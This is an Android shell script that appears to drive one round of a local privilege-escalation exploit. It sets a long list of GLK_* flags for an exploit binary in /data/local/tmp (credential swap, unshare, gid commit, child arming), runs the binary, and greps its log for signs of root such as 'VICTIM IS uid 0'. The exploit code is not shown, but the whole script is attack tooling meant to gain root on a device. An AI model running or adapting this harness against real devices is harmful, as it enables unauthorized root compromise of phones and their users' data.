#!/system/bin/sh
# Round 95: validate the swap target with one read, then U -> cred -> S.
BIN=/data/local/tmp/glkMJ
LOG=/data/local/tmp/l5_r97.log
export GLK_L5=1
export GLK_TARGET_CHECK1=1
export GLK_HKIP_UNSHARE=1
export GLK_GID_COMMIT=1
export GLK_L5_ATTEMPTS=2
export GLK_SIGKICK=1
export GLK_NO_PUNCH=1
export GLK_NO_LOCK=1
export GLK_SHIFT=4
export GLK_CLEAN=1
export GLK_OWNER_ZERO=1
export GLK_RELEASE_PIPE=1
export GLK_FAKE_TOP=1
export GLK_ONE_CALL=1
export GLK_NO_FALLBACK=1
export GLK_TASK_OWNER=1
export GLK_ONE_SHOT=1
export GLK_ARM_CHILD=1
export GLK_LOCK_ZEROSLOT=1
export GLK_TIF_FIX=1
export GLK_SLOT_FILE=/data/local/tmp/gl.slot
cd /data/local/tmp
timeout 600 $BIN --load-prebuilt-profile ./profile.bin > $LOG 2>&1
sync
echo "=== round95 verdicts ==="
grep -a "L5 target:" $LOG
grep -a "L5 unshare:" $LOG
grep -a "L5 gid commit:" $LOG
grep -a "child uid" $LOG
grep -a "VICTIM IS uid 0" $LOG
